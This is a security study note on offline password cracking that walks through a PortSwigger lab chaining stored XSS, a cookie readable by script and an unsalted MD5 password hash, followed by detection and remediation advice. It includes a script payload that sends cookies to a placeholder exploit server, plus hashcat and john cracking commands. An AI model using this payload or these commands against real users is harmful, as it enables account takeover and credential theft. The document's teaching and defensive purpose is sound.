# Offline Password Cracking

Once a password hash leaves the application, every control the application had stops applying. No rate limit, no lockout, no logging, no alert — just hardware and time.

> [!warning] Authorised use only
> Cracking recovers a real person's password, and it is a credential compromise whether or not you use it. The lab's route runs through XSS against another user, which is an attack on a third party. Test with accounts you created, keep any recovered hash or password as client-confidential material, and destroy working files when the engagement ends.

---

## Overview

This lab chains three separate defects into a complete takeover, and the chain is the lesson:

```text
1. XSS in the comment feature            → attacker runs script in the victim's browser
2. Persistent cookie readable by script  → cookie exfiltrated  (no HttpOnly)
3. Cookie contains username:md5(password) → hash cracked offline, no server contact
```

Remove any one link and the attack fails. `HttpOnly` alone stops step 2. A token that is a random server-side reference rather than a derived value stops step 3 — the attacker would hold a session, not a password.

The defining property of the offline half is that **the defender has no visibility and no control**. Every protection discussed elsewhere in this module operates at the point of an authentication request. Here there are no requests: the attacker has the hash on their own hardware and can attempt billions of guesses per second against unsalted MD5.

Classification: [CWE-916](https://cwe.mitre.org/data/definitions/916.html) *Use of Password Hash With Insufficient Computational Effort*, [CWE-522](https://cwe.mitre.org/data/definitions/522.html), [CWE-1004](https://cwe.mitre.org/data/definitions/1004.html) *Sensitive Cookie Without HttpOnly Flag*.

---

## How It Works

### Why hash choice is the whole game

Cracking rate is a property of the algorithm, not of the attacker's cleverness:

| Algorithm | Design goal | Consequence |
| --- | --- | --- |
| MD5, SHA-1, SHA-256 | **Fast** — built for integrity | Billions of guesses per second on a GPU |
| bcrypt | Deliberately slow, tunable cost | Thousands per second |
| scrypt, Argon2id | Slow **and** memory-hard | Resists GPU and ASIC parallelism |

A fast hash is not a weak hash in the cryptographic sense — MD5's collision weaknesses are irrelevant here. It is unsuitable for passwords because it was designed to be quick, and password hashing needs the opposite.

### Salting changes the economics, not the outcome

An unsalted hash can be looked up in a precomputed table or attacked across every user at once. A per-user salt forces the attacker to attack each hash separately and defeats rainbow tables entirely. It does not slow down a targeted attack on one hash — only the cost factor does that.

### Where hashes escape

The lab uses a cookie, which is unusual. In practice they leak through database compromise, SQL injection, a backup on unprotected storage, a log capturing a request body, or an exposed `.git` directory containing a fixture file.

---

## Finding It

**1. Look for anything password-derived on the client.** Decode every long-lived cookie and inspect `localStorage`. A 32-character hex string beside a username is the signature.

**2. Identify the algorithm by length.** 32 hex characters is MD5, 40 is SHA-1, 64 is SHA-256. A string beginning `$2y$` is bcrypt and the finding is much less severe; `$argon2id$` less severe still.

**3. Check `HttpOnly` on every authentication cookie.** Its absence is what makes step 2 possible and is a finding on its own.

**4. Check for XSS anywhere on the origin.** A cookie without `HttpOnly` is only exploitable if script execution is available — the two findings are worth much more together, and the report should say so.

**5. Crack against a wordlist first.** Real passwords come from wordlists far more often than from exhaustive search.

```bash
# MD5 (hashcat mode 0) against a wordlist with rules.
hashcat -m 0 -a 0 hashes.txt rockyou.txt -r rules/best64.rule

john --format=raw-md5 --wordlist=rockyou.txt hashes.txt
john --show --format=raw-md5 hashes.txt
```

**6. Report the chain, not the links.** "MD5 in a cookie" and "missing `HttpOnly`" and "stored XSS" are three medium findings that will each be deferred. Together they are account takeover, and should be written as one demonstrated path.

---

## Exploitation

### Lab walkthrough — PortSwigger `offline-password-cracking`

**Credentials:** `wiener:peter` — **Goal:** delete Carlos's account.

1. Log in as `wiener` with **Stay logged in** ticked, and inspect the cookie in the proxy. Base64-decoded it has the form:

   ```text
   wiener:51dc30ddc473d43a6011e9ebba6ca770
   ```

   That hex value is `md5("peter")` — your own password, hashed and handed to the client.

2. Post a comment containing a payload that exfiltrates cookies to your exploit server:

   ```html
   <script>document.location='https://YOUR-EXPLOIT-SERVER/exfil?c='+document.cookie</script>
   ```

3. The simulated victim views the comment. Open the exploit server's **access log** and read Carlos's `stay-logged-in` cookie from the query string.
4. Base64-decode it:

   ```text
   carlos:26323c16d5f4dabff3bb136f2460a943
   ```

5. Crack the hash. It is unsalted MD5 of a common passphrase:

   ```bash
   echo '26323c16d5f4dabff3bb136f2460a943' > carlos.hash
   hashcat -m 0 -a 0 carlos.hash rockyou.txt
   # → onceuponatime
   ```

6. Log in as `carlos` with the recovered password, open **My account**, and delete the account to solve the lab.

Lab: <https://portswigger.net/web-security/authentication/other-mechanisms/lab-offline-password-cracking>

> [!note]
> Step 1 is where the finding actually lives. Before exfiltrating anything, decoding your *own* cookie shows that the application hands every user a hash of their own password — which is reportable without touching another account at all.

---

## Impact

- **Account takeover**, with the recovered value being the user's real password rather than a session token.
- **Credential exposure beyond this application.** Users reuse passwords, so a cracked credential is a liability to every other service they hold an account on.
- **Undetectable recovery.** The cracking phase generates no traffic and no logs. The first observable event is a successful login with correct credentials.
- **Population-scale exposure** where a store is exfiltrated: fast unsalted hashing means most of the corpus falls, not just the weak tail.
- **Persistence.** A password survives session invalidation and cookie revocation; only a rotation evicts the attacker.

---

## Detection

Split the chain, because the two halves have opposite detectability.

**The theft — detectable.**

- **Cookie exfiltration in outbound requests.** Requests to external hosts whose query strings or bodies contain cookie-shaped values. A CSP with `report-uri` surfaces the injected script directly, reported by real browsers.
- **Stored-XSS payload signatures** in user-generated content at write time — `<script`, `document.cookie`, `document.location` — and content-security violations at read time.
- **Session or persistent tokens presented from a new device, network or geography**, which is the moment a stolen cookie is used.

**The cracking — undetectable, by construction.**

- No requests reach you. There is no rate to limit, no counter to increment, no log line to write. This is the reason hash choice matters more than any monitoring you could deploy.

**The consequence — detectable, and where to concentrate.**

- **Successful authentication from an unexpected context** for the account whose cookie was stolen — impossible travel, new device fingerprint, unusual hour.
- **Credential-stuffing patterns elsewhere** using the recovered password, if you can correlate across properties.
- **Monitor your own corpus.** Periodically run your credential store against breach corpora and cracking rules in an isolated environment. The proportion that falls is your real exposure, and it is the number to take to a decision about migrating hashes.

> [!warning]
> **The asymmetry to internalise.** Every other note in this module describes a control that operates at request time. Once a hash is exfiltrated, none of them apply — no lockout, no MFA on the cracking, no alerting. The only controls that survive exfiltration are the ones baked into the stored value: a slow, salted, memory-hard KDF.

---

## Remediation

### 1. Never derive a client-side value from the password

The persistent cookie must be a random server-side reference, not `username:hash(password)`. This removes the class — see [[Testing-for-Vulnerable-Remember-Password]] for the selector/validator pattern.

### 2. Use a memory-hard KDF

**Argon2id** preferred; scrypt or bcrypt acceptable. Per-user random salt, tuned cost. Migrate existing fast hashes by re-hashing on next successful login and forcing a reset for accounts that do not return.

### 3. Set `HttpOnly` on every authentication cookie

Plus `Secure` and `SameSite`. This alone breaks the lab's chain at step 2.

### 4. Fix the XSS

Contextual output encoding and a strict Content-Security-Policy. Defence in depth for the cookie, and it closes far more than this attack.

### 5. Reject breached passwords at the point of setting

The most effective single control against cracking, because it removes the passwords that fall first. See [[Testing-for-Weak-Password-Policy]].

### 6. Enforce MFA

So a cracked password alone is insufficient.

### 7. Rotate on evidence of compromise

Treat any exfiltrated hash as a compromised password: force a reset, invalidate all sessions and persistent tokens, and notify.

---

## References

- [PortSwigger Web Security Academy — Offline password cracking](https://portswigger.net/web-security/authentication/other-mechanisms/lab-offline-password-cracking)
- [OWASP Cheat Sheet — Password Storage](https://cheatsheetseries.owasp.org/cheatsheets/Password_Storage_Cheat_Sheet.html)
- [OWASP Cheat Sheet — Session Management](https://cheatsheetseries.owasp.org/cheatsheets/Session_Management_Cheat_Sheet.html)
- [NIST SP 800-63B §5.1.1.2 — Memorized secret verifiers](https://pages.nist.gov/800-63-3/sp800-63b.html)
- [RFC 9106 — Argon2 memory-hard function for password hashing](https://www.rfc-editor.org/rfc/rfc9106.html)
- [CWE-916 — Use of Password Hash With Insufficient Computational Effort](https://cwe.mitre.org/data/definitions/916.html)
- [CWE-1004 — Sensitive Cookie Without 'HttpOnly' Flag](https://cwe.mitre.org/data/definitions/1004.html)

---

## Related

- [[Brute-forcing-a-Stay-Logged-In-Cookie]] — the same cookie design attacked online instead of offline.
- [[Testing-for-Vulnerable-Remember-Password]] — the control that should have prevented the derived token.
- [[Testing-for-Weak-Password-Policy]] — why the recovered password was in a wordlist.
- Hashcat — GPU cracking, modes and rule files.
- John-the-Ripper — the alternative cracker and its format autodetection.
- Password-Cracking — the wider cracking topic.
- [[Cookies]] — `HttpOnly`, `Secure` and `SameSite`.
- [[Authentication-Testing]] — the module model.
